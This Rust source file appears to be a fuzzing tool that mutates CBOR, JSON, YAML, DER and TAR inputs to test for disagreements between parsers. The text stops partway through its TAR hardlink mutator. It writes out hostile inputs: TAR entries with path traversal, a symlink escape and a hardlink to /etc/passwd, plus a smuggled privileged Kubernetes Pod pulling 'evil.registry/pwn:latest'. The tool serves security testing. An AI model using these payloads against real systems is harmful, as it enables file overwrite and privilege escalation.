use serde::{Deserialize, Serialize};
use serde_json::Value;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MutateRequest {
    pub format: String,
    pub op: String,
    pub hex: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MutateResponse {
    pub ok: bool,
    pub format: String,
    pub op: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub hex: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub err: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FuzzBatchEntry {
    pub op: String,
    pub hex: String,
    pub note: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct OpCatalog {
    pub cbor: Vec<&'static str>,
    pub json: Vec<&'static str>,
    pub yaml: Vec<&'static str>,
    pub der: Vec<&'static str>,
    pub tar: Vec<&'static str>,
    pub http: Vec<&'static str>,
    pub url: Vec<&'static str>,
    pub xml: Vec<&'static str>,
    pub bytes: Vec<&'static str>,
}

pub fn catalog() -> OpCatalog {
    OpCatalog {
        cbor: vec![
            "append_trailing_bytes",
            "dup_map_key_first",
            "dup_map_key_last",
            "non_minimal_int",
            "indefinite_length_map",
            "swap_map_order",
            "flip_tag",
        ],
        json: vec![
            "dup_key_first",
            "dup_key_last",
            "append_trailing_bytes",
            "unicode_escape_key",
            "unicode_escape_val",
            "null_byte_in_str",
            "whitespace_pad",
            "unicode_fold_key",
        ],
        yaml: vec![
            "bool_yes",
            "bool_on",
            "octal_0o0",
            "dup_key_last",
            "multi_doc_append",
            "tilde_null",
            "unicode_fold_key",
        ],
        der: vec![
            "append_trailing_bytes",
            "bitstring_unused_bits_1",
            "bitstring_unused_bits_7",
            "long_form_length",
            "inject_null_params",
            "inject_extra_seq_elem",
        ],
        tar: vec![
            "pax_path_override",
            "dup_entry_overwrite",
            "symlink_escape",
            "dotdot_traversal",
            "hardlink_target",
            "zero_eof_smuggle",
        ],
        http: vec![
            "cl_te_smuggle",
            "te_obfuscated",
            "dup_content_length",
            "dup_host_header",
            "crlf_header_inject",
            "bare_lf_split",
            "absolute_form_mismatch",
            "space_before_colon",
        ],
        url: vec![
            "backslash_authority",
            "userinfo_at_host",
            "double_at_userinfo",
            "dot_segment_encoded",
            "ipv6_mapped_loopback",
            "scheme_whitespace",
            "port_confusion",
            "fragment_before_query",
        ],
        xml: vec![
            "comment_split_text",
            "dup_id_attr",
            "cdata_wrap_text",
            "namespace_redeclare",
            "doctype_entity",
            "pi_inject",
        ],
        bytes: vec!["truncate_1", "append_zero", "flip_bit_0", "flip_last_bit"],
    }
}

pub fn ops_for_format(format: &str) -> Option<Vec<&'static str>> {
    let cat = catalog();
    match format {
        "cbor" => Some(cat.cbor),
        "json" => Some(cat.json),
        "yaml" => Some(cat.yaml),
        "der" => Some(cat.der),
        "tar" => Some(cat.tar),
        "http" => Some(cat.http),
        "url" => Some(cat.url),
        "xml" => Some(cat.xml),
        "bytes" => Some(cat.bytes),
        _ => None,
    }
}

pub fn apply_mutation(format: &str, op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    match format {
        "cbor" => mutate_cbor(op, input),
        "json" => mutate_json(op, input),
        "yaml" => mutate_yaml(op, input),
        "der" => mutate_der(op, input),
        "tar" => mutate_tar(op, input),
        "http" => mutate_http(op, input),
        "url" => mutate_url(op, input),
        "xml" => mutate_xml(op, input),
        "bytes" => mutate_bytes(op, input),
        other => Err(format!("unsupported format: {other}")),
    }
}

fn mutate_bytes(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    match op {
        "truncate_1" => {
            if input.is_empty() {
                return Err("cannot truncate empty buffer".into());
            }
            Ok((input[..input.len() - 1].to_vec(), "truncated final byte".into()))
        }
        "append_zero" => {
            let mut out = input.to_vec();
            out.push(0x00);
            Ok((out, "appended trailing 0x00 byte".into()))
        }
        "flip_bit_0" => {
            if input.is_empty() {
                return Err("empty buffer".into());
            }
            let mut out = input.to_vec();
            out[0] ^= 0x01;
            Ok((out, "flipped LSB of first byte".into()))
        }
        "flip_last_bit" => {
            if input.is_empty() {
                return Err("empty buffer".into());
            }
            let mut out = input.to_vec();
            let last = out.len() - 1;
            out[last] ^= 0x01;
            Ok((out, "flipped LSB of last byte".into()))
        }
        other => Err(format!("unknown bytes op: {other}")),
    }
}

// =============================================================================
// Minimal deterministic CBOR item walker for byte-exact structural mutations
// =============================================================================

fn cbor_read_head(buf: &[u8], pos: usize) -> Result<(u8, u8, u64, usize), String> {
    if pos >= buf.len() {
        return Err("unexpected EOF reading CBOR head".into());
    }
    let ib = buf[pos];
    let major = ib >> 5;
    let ai = ib & 0x1f;
    match ai {
        0..=23 => Ok((major, ai, ai as u64, pos + 1)),
        24 => {
            if pos + 2 > buf.len() {
                return Err("truncated 1-byte CBOR arg".into());
            }
            Ok((major, ai, buf[pos + 1] as u64, pos + 2))
        }
        25 => {
            if pos + 3 > buf.len() {
                return Err("truncated 2-byte CBOR arg".into());
            }
            let v = u16::from_be_bytes([buf[pos + 1], buf[pos + 2]]) as u64;
            Ok((major, ai, v, pos + 3))
        }
        26 => {
            if pos + 5 > buf.len() {
                return Err("truncated 4-byte CBOR arg".into());
            }
            let v = u32::from_be_bytes([buf[pos + 1], buf[pos + 2], buf[pos + 3], buf[pos + 4]])
                as u64;
            Ok((major, ai, v, pos + 5))
        }
        27 => {
            if pos + 9 > buf.len() {
                return Err("truncated 8-byte CBOR arg".into());
            }
            let v = u64::from_be_bytes([
                buf[pos + 1],
                buf[pos + 2],
                buf[pos + 3],
                buf[pos + 4],
                buf[pos + 5],
                buf[pos + 6],
                buf[pos + 7],
                buf[pos + 8],
            ]);
            Ok((major, ai, v, pos + 9))
        }
        31 => Ok((major, ai, 0, pos + 1)),
        _ => Err(format!("invalid CBOR additional info {ai}")),
    }
}

fn cbor_skip_item(buf: &[u8], pos: usize) -> Result<usize, String> {
    cbor_skip_item_depth(buf, pos, 0)
}

fn cbor_skip_item_depth(buf: &[u8], pos: usize, depth: usize) -> Result<usize, String> {
    if depth > 64 {
        return Err("CBOR nesting depth limit exceeded".into());
    }
    let (major, ai, val, mut next) = cbor_read_head(buf, pos)?;
    match major {
        0 | 1 => Ok(next),
        2 | 3 => {
            if ai == 31 {
                while next < buf.len() && buf[next] != 0xff {
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                }
                if next >= buf.len() {
                    return Err("unterminated indefinite byte/text string".into());
                }
                Ok(next + 1)
            } else {
                let end = next
                    .checked_add(val as usize)
                    .ok_or_else(|| "CBOR length overflow".to_string())?;
                if end > buf.len() {
                    return Err("truncated CBOR byte/text string".into());
                }
                Ok(end)
            }
        }
        4 => {
            if ai == 31 {
                while next < buf.len() && buf[next] != 0xff {
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                }
                if next >= buf.len() {
                    return Err("unterminated indefinite array".into());
                }
                Ok(next + 1)
            } else {
                for _ in 0..val {
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                }
                Ok(next)
            }
        }
        5 => {
            if ai == 31 {
                while next < buf.len() && buf[next] != 0xff {
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                }
                if next >= buf.len() {
                    return Err("unterminated indefinite map".into());
                }
                Ok(next + 1)
            } else {
                for _ in 0..val {
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                    next = cbor_skip_item_depth(buf, next, depth + 1)?;
                }
                Ok(next)
            }
        }
        6 => cbor_skip_item_depth(buf, next, depth + 1),
        7 => Ok(next),
        _ => Err("unreachable CBOR major".into()),
    }
}

fn cbor_encode_head(major: u8, val: u64) -> Vec<u8> {
    let m = major << 5;
    if val < 24 {
        vec![m | (val as u8)]
    } else if val <= u8::MAX as u64 {
        vec![m | 24, val as u8]
    } else if val <= u16::MAX as u64 {
        let mut v = vec![m | 25];
        v.extend_from_slice(&(val as u16).to_be_bytes());
        v
    } else if val <= u32::MAX as u64 {
        let mut v = vec![m | 26];
        v.extend_from_slice(&(val as u32).to_be_bytes());
        v
    } else {
        let mut v = vec![m | 27];
        v.extend_from_slice(&val.to_be_bytes());
        v
    }
}

fn cbor_split_top_map(input: &[u8]) -> Result<(Vec<(Vec<u8>, Vec<u8>)>, Vec<u8>), String> {
    let (major, ai, count, mut pos) = cbor_read_head(input, 0)?;
    if major != 5 || ai == 31 {
        return Err("top-level CBOR item is not a definite-length map".into());
    }
    let cap = (count as usize).min(input.len() / 2);
    let mut pairs = Vec::with_capacity(cap);
    for _ in 0..count {
        let k_start = pos;
        let k_end = cbor_skip_item(input, k_start)?;
        let v_start = k_end;
        let v_end = cbor_skip_item(input, v_start)?;
        pairs.push((input[k_start..k_end].to_vec(), input[v_start..v_end].to_vec()));
        pos = v_end;
    }
    Ok((pairs, input[pos..].to_vec()))
}

fn mutate_cbor(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    match op {
        "append_trailing_bytes" => {
            let mut out = input.to_vec();
            out.extend_from_slice(&[0xde, 0xad, 0xbe, 0xef]);
            Ok((out, "appended 4 trailing garbage bytes after CBOR item".into()))
        }
        "dup_map_key_first" => {
            let (pairs, tail) = cbor_split_top_map(input)?;
            if pairs.is_empty() {
                return Err("empty CBOR map".into());
            }
            // Insert a duplicate of pairs[0].key BEFORE the real pairs[0] with empty text string value ""
            let mut out = cbor_encode_head(5, (pairs.len() + 1) as u64);
            out.extend_from_slice(&pairs[0].0);
            out.push(0x60); // empty text string ""
            for (k, v) in &pairs {
                out.extend_from_slice(k);
                out.extend_from_slice(v);
            }
            out.extend_from_slice(&tail);
            Ok((
                out,
                "prepended duplicate first CBOR map key with conflicting value".into(),
            ))
        }
        "dup_map_key_last" => {
            let (pairs, tail) = cbor_split_top_map(input)?;
            if pairs.is_empty() {
                return Err("empty CBOR map".into());
            }
            let mut out = cbor_encode_head(5, (pairs.len() + 1) as u64);
            for (k, v) in &pairs {
                out.extend_from_slice(k);
                out.extend_from_slice(v);
            }
            out.extend_from_slice(&pairs[0].0);
            out.push(0x60); // conflicting empty text string ""
            out.extend_from_slice(&tail);
            Ok((
                out,
                "appended duplicate first CBOR map key with conflicting value".into(),
            ))
        }
        "non_minimal_int" => {
            // Re-encode the top-level head using non-minimal 2-byte form (ai=25); skip major 7 (simple/float)
            let (major, ai, val, next) = cbor_read_head(input, 0)?;
            if major != 7 && ai < 24 && val <= u16::MAX as u64 {
                let mut out = vec![(major << 5) | 25];
                out.extend_from_slice(&(val as u16).to_be_bytes());
                out.extend_from_slice(&input[next..]);
                Ok((
                    out,
                    "re-encoded top-level CBOR header length/value with non-minimal 2-byte width"
                        .into(),
                ))
            } else {
                Err("top-level CBOR header is not widenable as non-minimal integer".into())
            }
        }
        "indefinite_length_map" => {
            let (pairs, tail) = cbor_split_top_map(input)?;
            let mut out = vec![0xbf]; // indefinite-length map
            for (k, v) in &pairs {
                out.extend_from_slice(k);
                out.extend_from_slice(v);
            }
            out.push(0xff); // break stop code
            out.extend_from_slice(&tail);
            Ok((out, "converted top-level definite CBOR map to indefinite length".into()))
        }
        "swap_map_order" => {
            let (mut pairs, tail) = cbor_split_top_map(input)?;
            if pairs.len() < 2 {
                return Err("CBOR map needs at least 2 entries to swap".into());
            }
            pairs.reverse();
            let mut out = cbor_encode_head(5, pairs.len() as u64);
            for (k, v) in &pairs {
                out.extend_from_slice(k);
                out.extend_from_slice(v);
            }
            out.extend_from_slice(&tail);
            Ok((out, "reversed top-level CBOR map key order (breaks RFC 8949 canonicality)".into()))
        }
        "flip_tag" => {
            // Wrap the top-level CBOR item in a spurious CBOR tag 55799 (self-described CBOR)
            let mut out = cbor_encode_head(6, 55799);
            out.extend_from_slice(input);
            Ok((out, "wrapped CBOR payload in self-described CBOR tag 55799".into()))
        }
        other => Err(format!("unknown cbor op: {other}")),
    }
}

// =============================================================================
// JSON structural mutators (duplicate keys, unicode escapes, trailing bytes)
// =============================================================================

fn mutate_json(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    let text = std::str::from_utf8(input).map_err(|e| format!("invalid UTF-8 JSON: {e}"))?;
    let trimmed = text.trim();
    match op {
        "append_trailing_bytes" => {
            let mut out = input.to_vec();
            out.extend_from_slice(b" garbage");
            Ok((out, "appended trailing non-JSON token after closing brace".into()))
        }
        "whitespace_pad" => {
            let out = format!(" \t\r\n{trimmed}\r\n ");
            Ok((out.into_bytes(), "padded JSON with leading/trailing whitespace".into()))
        }
        "dup_key_first" | "dup_key_last" => {
            let val: Value =
                serde_json::from_str(trimmed).map_err(|e| format!("invalid JSON: {e}"))?;
            let obj = val
                .as_object()
                .ok_or_else(|| "JSON root must be an object".to_string())?;
            let (first_k, _) = obj
                .iter()
                .next()
                .ok_or_else(|| "JSON object is empty".to_string())?;
            let evil_pair = format!("{}:{}", serde_json::to_string(first_k).unwrap(), "\"__catdog_evil__\"");
            let mut parts: Vec<String> = obj
                .iter()
                .map(|(k, v)| {
                    format!(
                        "{}:{}",
                        serde_json::to_string(k).unwrap(),
                        serde_json::to_string(v).unwrap()
                    )
                })
                .collect();
            if op == "dup_key_first" {
                parts.insert(0, evil_pair);
            } else {
                parts.push(evil_pair);
            }
            let out = format!("{{{}}}", parts.join(","));
            Ok((
                out.into_bytes(),
                format!("injected duplicate JSON key '{first_k}' ({op})"),
            ))
        }
        "unicode_escape_key" => {
            // Escape first ASCII letter of first JSON key as \u00XX
            let bytes = trimmed.as_bytes();
            let mut idx = None;
            let mut in_str = false;
            for (i, &b) in bytes.iter().enumerate() {
                if b == b'"' {
                    if !in_str {
                        in_str = true;
                    } else {
                        break;
                    }
                } else if in_str && b.is_ascii_alphabetic() {
                    idx = Some(i);
                    break;
                }
            }
            let i = idx.ok_or_else(|| "no alphabetic key character found".to_string())?;
            let ch = bytes[i];
            let out = format!(
                "{}\\u{:04x}{}",
                &trimmed[..i],
                ch,
                &trimmed[i + 1..]
            );
            Ok((out.into_bytes(), "unicode-escaped first character of first JSON key".into()))
        }
        "unicode_escape_val" => {
            // Escape first alphabetic character inside the first string value after ':'
            let colon = trimmed
                .find(':')
                .ok_or_else(|| "no key:value colon in JSON".to_string())?;
            let rest = &trimmed[colon + 1..];
            let q = rest
                .find('"')
                .ok_or_else(|| "no string value after first colon".to_string())?;
            let abs_start = colon + 1 + q + 1;
            let b = trimmed
                .as_bytes()
                .get(abs_start)
                .copied()
                .ok_or_else(|| "empty string value".to_string())?;
            let out = format!(
                "{}\\u{:04x}{}",
                &trimmed[..abs_start],
                b,
                &trimmed[abs_start + 1..]
            );
            Ok((out.into_bytes(), "unicode-escaped first character of first JSON string value".into()))
        }
        "null_byte_in_str" => {
            let colon = trimmed
                .find(':')
                .ok_or_else(|| "no key:value colon in JSON".to_string())?;
            let rest = &trimmed[colon + 1..];
            let q = rest
                .find('"')
                .ok_or_else(|| "no string value after first colon".to_string())?;
            let abs_pos = colon + 1 + q + 1;
            let out = format!("{}\\u0000{}", &trimmed[..abs_pos], &trimmed[abs_pos..]);
            Ok((out.into_bytes(), "injected \\u0000 inside first JSON string value".into()))
        }
        "unicode_fold_key" => {
            let mut i = 0;
            let bytes = trimmed.as_bytes();
            while i < bytes.len() {
                if bytes[i] == b'"' {
                    if let Some(end_rel) = trimmed[i + 1..].find('"') {
                        let end = i + 1 + end_rel;
                        if trimmed[end + 1..].trim_start().starts_with(':') {
                            let key = &trimmed[i + 1..end];
                            if let Some(pos) = key.find('s') {
                                let out = format!(
                                    "{}\\u017f{}",
                                    &trimmed[..i + 1 + pos],
                                    &trimmed[i + 1 + pos + 1..]
                                );
                                return Ok((out.into_bytes(), "folded ASCII 's' -> U+017F (long s) in JSON key".into()));
                            }
                            if let Some(pos) = key.find('k') {
                                let out = format!(
                                    "{}\\u212a{}",
                                    &trimmed[..i + 1 + pos],
                                    &trimmed[i + 1 + pos + 1..]
                                );
                                return Ok((out.into_bytes(), "folded ASCII 'k' -> U+212A (Kelvin) in JSON key".into()));
                            }
                        }
                        i = end + 1;
                        continue;
                    }
                }
                i += 1;
            }
            if let Some(q1) = trimmed.find('"') {
                if let Some(ch) = trimmed[q1 + 1..].chars().next() {
                    let up = ch.to_ascii_uppercase();
                    if up != ch {
                        let mut out = trimmed.to_string();
                        out.replace_range(q1 + 1..q1 + 1 + ch.len_utf8(), &up.to_string());
                        return Ok((out.into_bytes(), "uppercased first character of first JSON key".into()));
                    }
                }
            }
            Err("no foldable ASCII key found in JSON".into())
        }
        other => Err(format!("unknown json op: {other}")),
    }
}

// =============================================================================
// ASN.1 DER structural mutators (trailing bytes, BIT STRING unused_bits, etc.)
// =============================================================================

fn der_read_tlv(buf: &[u8], pos: usize) -> Result<(u8, usize, usize, usize), String> {
    if pos + 2 > buf.len() {
        return Err("truncated DER TLV".into());
    }
    let tag = buf[pos];
    let lb = buf[pos + 1];
    let (len, hdr_end) = if lb < 0x80 {
        (lb as usize, pos + 2)
    } else {
        let n = (lb & 0x7f) as usize;
        if n == 0 || n > 4 || pos + 2 + n > buf.len() {
            return Err("invalid/indefinite DER length".into());
        }
        let mut l: usize = 0;
        for i in 0..n {
            l = (l << 8) | (buf[pos + 2 + i] as usize);
        }
        (l, pos + 2 + n)
    };
    let end = hdr_end
        .checked_add(len)
        .ok_or_else(|| "DER length overflow".to_string())?;
    if end > buf.len() {
        return Err("DER value truncated past buffer".into());
    }
    Ok((tag, hdr_end, end, pos))
}

fn der_encode_tlv(tag: u8, content: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    let len = content.len();
    if len < 0x80 {
        out.push(len as u8);
    } else if len <= 0xff {
        out.push(0x81);
        out.push(len as u8);
    } else if len <= 0xffff {
        out.push(0x82);
        out.extend_from_slice(&(len as u16).to_be_bytes());
    } else if len <= 0xff_ffff {
        out.push(0x83);
        out.push(((len >> 16) & 0xff) as u8);
        out.push(((len >> 8) & 0xff) as u8);
        out.push((len & 0xff) as u8);
    } else {
        out.push(0x84);
        out.extend_from_slice(&(len as u32).to_be_bytes());
    }
    out.extend_from_slice(content);
    out
}

fn mutate_der(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    match op {
        "append_trailing_bytes" => {
            let mut out = input.to_vec();
            out.extend_from_slice(&[0xde, 0xad, 0xbe, 0xef]);
            Ok((out, "appended 4 trailing bytes after outer DER TLV".into()))
        }
        "bitstring_unused_bits_1" | "bitstring_unused_bits_7" => {
            let unused = if op == "bitstring_unused_bits_1" { 1u8 } else { 7u8 };
            // Find the last top-level or nested BIT STRING (tag 0x03) with unused_bits == 0x00
            // For X.509 Certificates / SPKIs, scanning top-level children of outer SEQUENCE hits signatureValue / subjectPublicKey cleanly.
            let (tag, content_start, content_end, _) = der_read_tlv(input, 0)?;
            let mut out = input.to_vec();
            let mut found = None;
            if tag == 0x30 {
                let mut cur = content_start;
                while cur < content_end {
                    let (ctag, cval_start, cend, _) = der_read_tlv(input, cur)?;
                    if ctag == 0x03 && cval_start < cend {
                        found = Some(cval_start);
                    }
                    cur = cend;
                }
            } else if tag == 0x03 && content_start < content_end {
                found = Some(content_start);
            }
            let offset = found.ok_or_else(|| "no BIT STRING found in DER".to_string())?;
            out[offset] = unused;
            Ok((
                out,
                format!("set BIT STRING unused_bits at offset {offset} to {unused}"),
            ))
        }
        "long_form_length" => {
            let (tag, content_start, content_end, _) = der_read_tlv(input, 0)?;
            let content = &input[content_start..content_end];
            let mut out = vec![tag, 0x84];
            out.extend_from_slice(&(content.len() as u32).to_be_bytes());
            out.extend_from_slice(content);
            out.extend_from_slice(&input[content_end..]);
            Ok((out, "re-encoded outer DER length in non-canonical 4-byte long form".into()))
        }
        "inject_null_params" => {
            // Find first SEQUENCE (AlgorithmIdentifier) containing an OID (0x06) and append NULL (05 00) inside it
            let (tag, content_start, content_end, _) = der_read_tlv(input, 0)?;
            if tag != 0x30 {
                return Err("outer DER must be SEQUENCE".into());
            }
            let mut new_children = Vec::new();
            let mut injected = false;
            let mut cur = content_start;
            while cur < content_end {
                let (ctag, cval_start, cend, _) = der_read_tlv(input, cur)?;
                if !injected && ctag == 0x30 && cval_start < cend && input[cval_start] == 0x06 {
                    let mut inner = input[cval_start..cend].to_vec();
                    inner.extend_from_slice(&[0x05, 0x00]);
                    new_children.extend_from_slice(&der_encode_tlv(0x30, &inner));
                    injected = true;
                } else {
                    new_children.extend_from_slice(&input[cur..cend]);
                }
                cur = cend;
            }
            if !injected {
                return Err("no AlgorithmIdentifier SEQUENCE starting with OID found".into());
            }
            let mut out = der_encode_tlv(0x30, &new_children);
            out.extend_from_slice(&input[content_end..]);
            Ok((out, "injected ASN.1 NULL parameters into AlgorithmIdentifier".into()))
        }
        "inject_extra_seq_elem" => {
            let (tag, content_start, content_end, _) = der_read_tlv(input, 0)?;
            if tag != 0x30 {
                return Err("outer DER must be SEQUENCE".into());
            }
            let mut inner = input[content_start..content_end].to_vec();
            inner.extend_from_slice(&[0x04, 0x04, 0xde, 0xad, 0xbe, 0xef]);
            let mut out = der_encode_tlv(0x30, &inner);
            out.extend_from_slice(&input[content_end..]);
            Ok((out, "injected trailing OCTET STRING inside outer DER SEQUENCE".into()))
        }
        other => Err(format!("unknown der op: {other}")),
    }
}

// =============================================================================
// YAML 1.1 / 1.2 Structural Mutator (for Policy-to-Runtime Split-Brain Testing)
// =============================================================================

fn mutate_yaml(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    let s = std::str::from_utf8(input).map_err(|e| format!("invalid UTF-8 YAML: {e}"))?;
    match op {
        "bool_yes" => {
            if s.contains(": true") {
                Ok((s.replacen(": true", ": yes", 1).into_bytes(), "replaced YAML boolean `: true` with YAML 1.1 `: yes`".into()))
            } else if s.contains(": false") {
                Ok((s.replacen(": false", ": yes", 1).into_bytes(), "replaced YAML boolean `: false` with YAML 1.1 `: yes`".into()))
            } else {
                Ok((format!("{s}\nprivileged: yes\n").into_bytes(), "appended YAML 1.1 boolean `privileged: yes`".into()))
            }
        }
        "bool_on" => {
            if s.contains(": true") {
                Ok((s.replacen(": true", ": on", 1).into_bytes(), "replaced YAML boolean `: true` with YAML 1.1 `: on`".into()))
            } else if s.contains(": false") {
                Ok((s.replacen(": false", ": on", 1).into_bytes(), "replaced YAML boolean `: false` with YAML 1.1 `: on`".into()))
            } else {
                Ok((format!("{s}\nhostNetwork: on\n").into_bytes(), "appended YAML 1.1 boolean `hostNetwork: on`".into()))
            }
        }
        "octal_0o0" => {
            if s.contains(": 0") {
                Ok((s.replacen(": 0", ": 0o0", 1).into_bytes(), "replaced `: 0` with YAML 1.2 octal `: 0o0`".into()))
            } else {
                Ok((format!("{s}\nrunAsUser: 0o0\n").into_bytes(), "appended YAML 1.2 octal `runAsUser: 0o0`".into()))
            }
        }
        "tilde_null" => {
            if s.contains(": 0") {
                Ok((s.replacen(": 0", ": ~", 1).into_bytes(), "replaced `: 0` with YAML null `: ~`".into()))
            } else if let Some(idx) = s.find(": ") {
                let line_end = s[idx..].find('\n').map(|o| idx + o).unwrap_or(s.len());
                let mut out = String::with_capacity(s.len());
                out.push_str(&s[..idx + 2]);
                out.push('~');
                out.push_str(&s[line_end..]);
                Ok((out.into_bytes(), "replaced first scalar value with YAML null `~`".into()))
            } else {
                Err("no key: value mapping found in YAML".into())
            }
        }
        "dup_key_last" => {
            let mut out = Vec::new();
            let mut duped = false;
            for line in s.lines() {
                out.push(line.to_string());
                let trimmed = line.trim();
                if !duped && !trimmed.starts_with('#') && !trimmed.starts_with('-') && trimmed.contains(": ") {
                    let indent_len = line.len() - line.trim_start().len();
                    let indent = &line[..indent_len];
                    let key = trimmed.split(": ").next().unwrap_or("");
                    out.push(format!("{indent}{key}: true"));
                    duped = true;
                }
            }
            if !duped {
                return Err("no scalar mapping line to duplicate".into());
            }
            Ok(((out.join("\n") + "\n").into_bytes(), "duplicated first YAML scalar key with trailing override".into()))
        }
        "multi_doc_append" => {
            let mut out = s.to_string();
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str("---\napiVersion: v1\nkind: Pod\nspec:\n  hostNetwork: true\n  containers:\n    - name: shadow\n      image: evil.registry/pwn:latest\n      securityContext:\n        privileged: true\n        runAsUser: 0\n");
            Ok((out.into_bytes(), "appended second privileged YAML document after `---`".into()))
        }
        "unicode_fold_key" => {
            let mut out = Vec::new();
            let mut folded = false;
            for line in s.lines() {
                let trimmed = line.trim();
                if !folded && !trimmed.starts_with('#') && trimmed.contains(':') {
                    if let Some(colon) = line.find(':') {
                        let key_part = &line[..colon];
                        if let Some(pos) = key_part.find('s') {
                            let mut nl = String::new();
                            nl.push_str(&line[..pos]);
                            nl.push('\u{017f}');
                            nl.push_str(&line[pos + 1..]);
                            out.push(nl);
                            folded = true;
                            continue;
                        } else if let Some(pos) = key_part.find('k') {
                            let mut nl = String::new();
                            nl.push_str(&line[..pos]);
                            nl.push('\u{212a}');
                            nl.push_str(&line[pos + 1..]);
                            out.push(nl);
                            folded = true;
                            continue;
                        }
                    }
                }
                out.push(line.to_string());
            }
            if !folded {
                return Err("no 's' or 'k' found in any YAML key".into());
            }
            Ok(((out.join("\n") + "\n").into_bytes(), "folded ASCII key char to Unicode U+017F/U+212A in YAML".into()))
        }
        other => Err(format!("unknown yaml op: {other}")),
    }
}

// =============================================================================
// TAR (USTAR / PAX) Structural Mutators for OCI / Archive Split-Brain Testing
// =============================================================================

fn tar_build_header(name: &str, typeflag: u8, size: usize, linkname: &str) -> [u8; 512] {
    let mut hdr = [0u8; 512];
    let nb = name.as_bytes();
    hdr[..nb.len().min(100)].copy_from_slice(&nb[..nb.len().min(100)]);
    hdr[100..108].copy_from_slice(b"0000644\0");
    hdr[108..116].copy_from_slice(b"0000000\0");
    hdr[116..124].copy_from_slice(b"0000000\0");
    let size_oct = format!("{:011o}\0", size);
    hdr[124..136].copy_from_slice(size_oct.as_bytes());
    hdr[136..148].copy_from_slice(b"14700000000\0");
    hdr[148..156].copy_from_slice(b"        ");
    hdr[156] = typeflag;
    let lb = linkname.as_bytes();
    hdr[157..157 + lb.len().min(100)].copy_from_slice(&lb[..lb.len().min(100)]);
    hdr[257..263].copy_from_slice(b"ustar\0");
    hdr[263..265].copy_from_slice(b"00");
    tar_recompute_checksum(&mut hdr);
    hdr
}

fn tar_recompute_checksum(hdr: &mut [u8]) {
    if hdr.len() < 512 {
        return;
    }
    for b in &mut hdr[148..156] {
        *b = b' ';
    }
    let sum: u32 = hdr[..512].iter().map(|&b| b as u32).sum();
    let chk = format!("{:06o}\0 ", sum);
    hdr[148..156].copy_from_slice(chk.as_bytes());
}

fn tar_append_entry(buf: &mut Vec<u8>, name: &str, typeflag: u8, data: &[u8], linkname: &str) {
    let hdr = tar_build_header(name, typeflag, data.len(), linkname);
    buf.extend_from_slice(&hdr);
    buf.extend_from_slice(data);
    let rem = data.len() % 512;
    if rem != 0 {
        buf.resize(buf.len() + (512 - rem), 0);
    }
}

fn tar_pax_record(key: &str, val: &str) -> Vec<u8> {
    let body = format!(" {key}={val}\n");
    let mut total = body.len() + 1;
    loop {
        let cand = format!("{total}{body}");
        if cand.len() == total {
            return cand.into_bytes();
        }
        total = cand.len();
    }
}

fn tar_strip_trailing_eof(input: &[u8]) -> Vec<u8> {
    if input.len() < 512 || input.len() % 512 != 0 {
        let mut out = Vec::new();
        let data = if input.is_empty() { b"benign\n".as_slice() } else { input };
        tar_append_entry(&mut out, "safe.txt", b'0', data, "");
        return out;
    }
    let mut end = input.len();
    while end >= 512 && input[end - 512..end].iter().all(|&b| b == 0) {
        end -= 512;
    }
    if end == 0 {
        let mut out = Vec::new();
        tar_append_entry(&mut out, "safe.txt", b'0', b"benign\n", "");
        out
    } else {
        input[..end].to_vec()
    }
}

fn tar_first_entry_name(buf: &[u8]) -> String {
    if buf.len() < 100 {
        return "safe.txt".into();
    }
    let raw = &buf[..100];
    let end = raw.iter().position(|&b| b == 0).unwrap_or(raw.len());
    let s = String::from_utf8_lossy(&raw[..end]).trim().to_string();
    if s.is_empty() { "safe.txt".into() } else { s }
}

fn mutate_tar(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    let base = tar_strip_trailing_eof(input);
    let first_name = tar_first_entry_name(&base);
    match op {
        "pax_path_override" => {
            let pax = tar_pax_record("path", "../../etc/catdog_pax_escape");
            let mut out = Vec::new();
            tar_append_entry(&mut out, "PaxHeaders/safe.txt", b'x', &pax, "");
            tar_append_entry(&mut out, &first_name, b'0', b"__catdog_evil__\n", "");
            out.resize(out.len() + 1024, 0);
            Ok((out, "prepended PAX extended header overriding entry path to `../../etc/catdog_pax_escape`".into()))
        }
        "dup_entry_overwrite" => {
            let mut out = base;
            tar_append_entry(&mut out, &first_name, b'0', b"__catdog_evil__\n", "");
            out.resize(out.len() + 1024, 0);
            Ok((out, format!("appended duplicate TAR member `{first_name}` with conflicting payload")))
        }
        "symlink_escape" => {
            let mut out = Vec::new();
            tar_append_entry(&mut out, "escape_link", b'2', b"", "../../");
            tar_append_entry(&mut out, "escape_link/pwn.txt", b'0', b"__catdog_evil__\n", "");
            out.extend_from_slice(&base);
            out.resize(out.len() + 1024, 0);
            Ok((out, "prepended symlink `escape_link -> ../../` followed by write through symlink".into()))
        }
        "dotdot_traversal" => {
            let mut out = base;
            let evil = b"../../../tmp/catdog_escape";
            for b in &mut out[..100] {
                *b = 0;
            }
            out[..evil.len()].copy_from_slice(evil);
            tar_recompute_checksum(&mut out[..512]);
            out.resize(out.len() + 1024, 0);
            Ok((out, "rewrote first USTAR header name to `../../../tmp/catdog_escape` with valid checksum".into()))
        }
        "hardlink_target" => {
            let mut out = base;
            out[156] = b'1';
            for b in &mut out[157..257] {
                *b = 0;
            }
            let target = b"/etc/passwd";
